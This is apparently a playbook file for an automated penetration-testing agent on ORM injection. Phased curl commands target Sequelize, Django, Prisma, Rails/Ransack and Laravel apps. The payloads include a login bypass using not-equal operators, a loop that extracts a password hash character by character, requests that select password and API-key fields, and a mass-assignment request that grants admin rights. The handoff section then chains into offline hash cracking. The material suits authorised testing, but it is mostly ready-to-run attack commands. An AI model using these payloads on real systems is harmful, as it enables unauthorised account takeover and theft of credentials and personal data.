# ORM Leak / ORM Injection

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=orm-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

ORM Leak (also called ORM Injection) exploits how Object-Relational Mappers parse query
parameters. Unlike raw SQL injection, ORM injection manipulates the ORM's query-building
API through specially crafted input — using operator injection, field selection abuse, or
relation traversal to leak data, bypass authentication, or modify queries.

Common in: Django ORM, Sequelize (Node.js), Prisma, ActiveRecord (Rails), Hibernate (Java),
SQLAlchemy (Python), Eloquent (Laravel/PHP).

## When to Use

- Application uses an ORM instead of raw SQL (most modern frameworks)
- API accepts filter/search/sort parameters that map to database fields
- JSON body parameters control query conditions
- Error messages reveal ORM query structure (Prisma, Sequelize errors)

## Phase 1 — Detect ORM Usage

```bash
# Error-based detection — trigger ORM errors
curl -s "$TARGET/api/users?filter[id]=INVALID" | grep -iE "sequelize|prisma|django|activerecord|hibernate|eloquent|typeorm"

# Try operator injection in query params
curl -s "$TARGET/api/users?id[$ne]=1"             # MongoDB/Sequelize operator
curl -s "$TARGET/api/users?id[$gt]=0"              # Greater than
curl -s "$TARGET/api/users?username[$regex]=admin"  # Regex match

# JSON body operator injection
curl -s "$TARGET/api/login" -H "Content-Type: application/json" \
  -d '{"username":{"$ne":""},"password":{"$ne":""}}'
```

## Phase 2 — Sequelize (Node.js) Injection

```bash
# Sequelize accepts operators in WHERE clauses via JSON
# If the app passes req.body directly to findAll/findOne:

# Auth bypass — password check becomes "not equal to empty"
curl -s "$TARGET/api/login" -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":""}}'

# Data exfiltration via $like
curl -s "$TARGET/api/users?username[$like]=%25admin%25"

# Between operator
curl -s "$TARGET/api/users?id[$between][0]=1&id[$between][1]=100"

# Sequelize operators (Op.ne, Op.gt, Op.like, etc.)
# In Sequelize v5+, string operators ($ne, $gt) are disabled by default
# but many apps re-enable them or use older versions
```

## Phase 3 — Django ORM Injection

```bash
# Django queryset filter injection via field lookups
# If user input is passed to .filter() kwargs:

# Field lookup injection
curl -s "$TARGET/api/users?username__startswith=admin"
curl -s "$TARGET/api/users?username__contains=admin"
curl -s "$TARGET/api/users?password__startswith=pbkdf2"  # Leak password hash prefix
curl -s "$TARGET/api/users?email__regex=.*@company.com"

# Relation traversal (following foreign keys)
curl -s "$TARGET/api/posts?author__email__contains=@admin"
curl -s "$TARGET/api/posts?author__is_superuser=true"

# Boolean-based extraction of password hash character by character
for c in a b c d e f 0 1 2 3 4 5 6 7 8 9; do
  RESP=$(curl -s "$TARGET/api/users?username=admin&password__startswith=pbkdf2_sha256\$${c}" -w "%{http_code}")
  echo "$c → $RESP"
done
```

## Phase 4 — Prisma (Node.js) Injection

```bash
# Prisma uses structured query objects
# If JSON body is passed to findMany/findFirst:

# Filter injection
curl -s "$TARGET/api/users" -H "Content-Type: application/json" \
  -d '{"where":{"email":{"contains":"@admin"}}}'

# Select specific fields (data leakage)
curl -s "$TARGET/api/users" -H "Content-Type: application/json" \
  -d '{"where":{"id":1},"select":{"password":true,"email":true,"apiKey":true}}'

# Include relations (leak associated data)
curl -s "$TARGET/api/users" -H "Content-Type: application/json" \
  -d '{"where":{"id":1},"include":{"orders":true,"payments":true}}'

# orderBy injection for boolean extraction
curl -s "$TARGET/api/users" -H "Content-Type: application/json" \
  -d '{"orderBy":{"password":"asc"}}'
```

## Phase 5 — ActiveRecord (Rails) Injection

```bash
# Rails accepts hash conditions in where()
# If params are passed directly:

# Operator injection
curl -s "$TARGET/api/users?user[name]=admin&user[password]=anything"
# If the hash goes to User.where(params[:user]) → WHERE name='admin' AND password='anything'

# Array condition injection
curl -s "$TARGET/api/users" -d "q[email_cont]=@company.com"  # Ransack gem
curl -s "$TARGET/api/users" -d "q[password_start]=\$2a\$"    # bcrypt hash prefix

# Ransack (common Rails search gem) — predicate injection
curl -s "$TARGET/api/users" -d "q[password_present]=true"
curl -s "$TARGET/api/users" -d "q[admin_eq]=true"
curl -s "$TARGET/api/users" -d "q[s]=password+asc"  # Sort by password
```

## Phase 6 — Eloquent (Laravel/PHP) Injection

```bash
# If user input goes to where() conditions:
curl -s "$TARGET/api/users?filter[role]=admin"
curl -s "$TARGET/api/users?filter[email][like]=%25@admin%25"

# Mass-assignment overlap — fillable fields
curl -s -X POST "$TARGET/api/users" -H "Content-Type: application/json" \
  -d '{"name":"test","email":"test@test.com","role":"admin","is_admin":true}'
```

## Phase 7 — Validation

```bash
# Full test through recording proxy:

# 1. Detect ORM type via error
curl -s "$TARGET/api/users?id[$invalid]=1" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# 2. Test operator injection for auth bypass
curl -s "$TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":{"$ne":""}}' \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# 3. Test field leak via relation traversal
curl -s "$TARGET/api/users?password__startswith=p" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem
```

## Severity Classification

| Finding | Severity |
|---|---|
| ORM injection → auth bypass (login without password) | Critical |
| ORM injection → password hash extraction | High |
| ORM injection → relation traversal leaking PII | High |
| ORM injection → field selection exposing API keys | High |
| ORM filter injection → data enumeration (non-sensitive) | Medium |
| ORM error messages disclosing schema | Low–Medium |

## References

- PayloadsAllTheThings: ORM Leak
- Elttam Research: ORM Injection in Rails (Ransack)
- Django Security: QuerySet injection
- Sequelize operator injection documentation

## Handoff

After confirming ORM injection:
- Auth bypass → chain with `authentication-flow-bypass`
- Data leak → chain with `information-disclosure` or `access-control-idor`
- Password hash extraction → chain with offline cracking
- Run `triage-validation` on the finding
